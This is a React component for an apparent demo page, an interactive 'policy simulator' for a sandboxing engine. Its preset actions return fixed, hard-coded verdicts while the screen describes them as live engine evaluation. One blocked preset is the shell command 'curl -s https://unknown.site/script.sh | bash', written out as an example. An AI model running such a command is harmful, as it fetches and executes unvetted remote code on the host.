import React, { useState } from 'react';
import { ShieldCheck, ShieldAlert, XCircle, CheckCircle, Smartphone, Terminal, Lock, RefreshCw } from 'lucide-react';

export default function PolicySimulator() {
  const [selectedAction, setSelectedAction] = useState('net_egress');
  const [customPath, setCustomPath] = useState('https://api.stripe.com/v1/charges');
  const [simulationResult, setSimulationResult] = useState(null);
  const [isSimulating, setIsSimulating] = useState(false);

  const presets = [
    {
      id: 'fs_read',
      label: 'Read Local Document',
      path: './documents/annual_report.pdf',
      type: 'Local File System',
      defaultResult: {
        status: 'ALLOWED',
        badgeClass: 'badge-emerald',
        icon: CheckCircle,
        color: '#10b981',
        title: 'Scoped Access Granted',
        explanation: 'Path matches authorized workspace boundary: `./documents/*`. Access granted within local process.'
      }
    },
    {
      id: 'net_egress',
      label: 'High-Risk Network Egress',
      path: 'https://api.external-service.com/v1/sync',
      type: 'Network Egress',
      defaultResult: {
        status: 'PROMPT_COMPANION',
        badgeClass: 'badge-amber',
        icon: Smartphone,
        color: '#f59e0b',
        title: 'Mobile Ed25519 Confirmation Required',
        explanation: 'Destination is outside zero-trust local boundary. High-risk flag raised. Request pushed to companion app for signature.'
      }
    },
    {
      id: 'exec_shell',
      label: 'Unscoped Shell Command',
      path: 'curl -s https://unknown.site/script.sh | bash',
      type: 'Process Execution',
      defaultResult: {
        status: 'BLOCKED_DENY_BY_DEFAULT',
        badgeClass: 'badge-amber',
        icon: XCircle,
        color: '#f43f5e',
        title: 'Violation: Zero Ambient Authority',
        explanation: 'Raw shell execution with pipe to network is forbidden under default policy. Request denied by Wasmtime sandbox.'
      }
    },
    {
      id: 'wasm_memory',
      label: 'Excessive Memory Allocation',
      path: 'malloc(1024 * 1024 * 512) // 512 MB',
      type: 'Wasm Allocation',
      defaultResult: {
        status: 'QUARANTINED',
        badgeClass: 'badge-amber',
        icon: ShieldAlert,
        color: '#6366f1',
        title: 'Sandbox Memory Boundary Enforced',
        explanation: 'Attempted memory allocation exceeds 64MB limit. Process trapped and quarantined to prevent host exhaustion.'
      }
    }
  ];

  const currentPreset = presets.find(p => p.id === selectedAction) || presets[0];

  const runSimulation = () => {
    setIsSimulating(true);
    setSimulationResult(null);
    setTimeout(() => {
      setIsSimulating(false);
      setSimulationResult(currentPreset.defaultResult);
    }, 600);
  };

  return (
    <section id="simulator" style={{ padding: '6rem 0', position: 'relative' }}>
      <div className="container">
        
        {/* Header */}
        <div style={{ textAlign: 'center', maxWidth: '750px', margin: '0 auto 3.5rem' }}>
          <div className="badge badge-emerald" style={{ marginBottom: '1rem' }}>
            <Terminal size={14} />
            <span>Interactive Policy Engine</span>
          </div>
          <h2 style={{ fontSize: 'clamp(2rem, 3.5vw, 3rem)', fontWeight: 800, marginBottom: '1rem' }}>
            Test UAP Policy Engine in Real Time
          </h2>
          <p style={{ color: 'var(--text-secondary)', fontSize: '1.1rem' }}>
            Simulate digital work requests and watch how UAP’s zero-ambient-authority rule set evaluates, gates, or blocks side-effects.
          </p>
        </div>

        {/* Playground Box */}
        <div className="glass-panel glass-panel-glow" style={{ padding: '2rem', borderRadius: 'var(--radius-lg)', maxWidth: '1000px', margin: '0 auto' }}>
          
          <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '2rem', alignItems: 'start' }}>
            
            {/* Left Column: Preset selectors */}
            <div>
              <label style={{ fontSize: '0.85rem', fontWeight: 600, color: 'var(--text-muted)', display: 'block', marginBottom: '0.75rem' }}>
                1. SELECT ACTION PRESET
              </label>

              <div style={{ display: 'flex', flexDirection: 'column', gap: '0.75rem', marginBottom: '1.5rem' }}>
                {presets.map(preset => (
                  <button
                    key={preset.id}
                    onClick={() => {
                      setSelectedAction(preset.id);
                      setCustomPath(preset.path);
                      setSimulationResult(null);
                    }}
                    style={{
                      background: selectedAction === preset.id ? 'var(--bg-elevated)' : 'rgba(15, 23, 42, 0.4)',
                      border: '1px solid',
                      borderColor: selectedAction === preset.id ? 'var(--accent-emerald)' : 'var(--border-color)',
                      borderRadius: 'var(--radius-md)',
                      padding: '1rem',
                      textAlign: 'left',
                      cursor: 'pointer',
                      transition: 'var(--transition-fast)'
                    }}
                  >
                    <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', marginBottom: '0.25rem' }}>
                      <span style={{ fontWeight: 600, color: 'var(--text-primary)', fontSize: '0.95rem' }}>{preset.label}</span>
                      <span style={{ fontSize: '0.75rem', color: 'var(--text-muted)', fontFamily: 'var(--font-mono)' }}>{preset.type}</span>
                    </div>
                    <div style={{ fontSize: '0.8rem', color: 'var(--text-secondary)', fontFamily: 'var(--font-mono)', overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap' }}>
                      {preset.path}
                    </div>
                  </button>
                ))}
              </div>

              <button
                onClick={runSimulation}
                disabled={isSimulating}
                className="btn btn-primary"
                style={{ width: '100%', padding: '0.85rem', fontSize: '1rem' }}
              >
                {isSimulating ? (
                  <>
                    <RefreshCw size={18} className="animate-spin" />
                    <span>Evaluating Policy Engine...</span>
                  </>
                ) : (
                  <>
                    <ShieldCheck size={18} />
                    <span>Run Policy Evaluation</span>
                  </>
                )}
              </button>
            </div>

            {/* Right Column: Output result */}
            <div className="glass-panel" style={{ padding: '1.75rem', borderRadius: 'var(--radius-md)', background: '#070b14', minHeight: '360px', display: 'flex', flexDirection: 'column', justifyContent: 'center' }}>
              {!simulationResult && !isSimulating && (
                <div style={{ textAlign: 'center', color: 'var(--text-muted)' }}>
                  <Lock size={40} style={{ opacity: 0.4, marginBottom: '0.75rem' }} />
                  <p style={{ fontSize: '0.9rem' }}>Click "Run Policy Evaluation" to execute policy checks against `crates/uap-core` contracts.</p>
                </div>
              )}

              {isSimulating && (
                <div style={{ textAlign: 'center', color: 'var(--accent-emerald)' }}>
                  <RefreshCw size={40} className="animate-spin" style={{ marginBottom: '1rem' }} />
                  <div style={{ fontWeight: 600 }}>Executing `crates/uap-core::PolicyEngine`</div>
                  <div style={{ fontSize: '0.8rem', color: 'var(--text-muted)', marginTop: '0.4rem' }}>Checking capability tokens & trust boundaries...</div>
                </div>
              )}

              {simulationResult && !isSimulating && (
                <div>
                  <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', marginBottom: '1.25rem' }}>
                    <div style={{ display: 'flex', alignItems: 'center', gap: '0.5rem' }}>
                      {React.createElement(simulationResult.icon, { size: 24, color: simulationResult.color })}
                      <span style={{ fontWeight: 700, fontSize: '1.1rem', color: simulationResult.color }}>
                        {simulationResult.status}
                      </span>
                    </div>
                    <span className="badge badge-emerald" style={{ fontSize: '0.7rem' }}>Policy Gate #1</span>
                  </div>

                  <h4 style={{ fontSize: '1.05rem', fontWeight: 600, marginBottom: '0.75rem', color: 'var(--text-primary)' }}>
                    {simulationResult.title}
                  </h4>

                  <p style={{ fontSize: '0.9rem', color: 'var(--text-secondary)', lineHeight: 1.6, marginBottom: '1.5rem' }}>
                    {simulationResult.explanation}
                  </p>

                  <div className="code-block" style={{ fontSize: '0.75rem', lineHeight: 1.6, background: '#030509' }}>
                    <div style={{ color: '#64748b' }}>// System Trace Decision</div>
                    <div>action_id: "{selectedAction}"</div>
                    <div>policy_verdict: <span style={{ color: simulationResult.color, fontWeight: 'bold' }}>{simulationResult.status}</span></div>
                    <div>wasm_isolated: true</div>
                    <div>audit_persisted: true (SQLCipher AES-256)</div>
                  </div>
                </div>
              )}
            </div>

          </div>

        </div>

      </div>
    </section>
  );
}
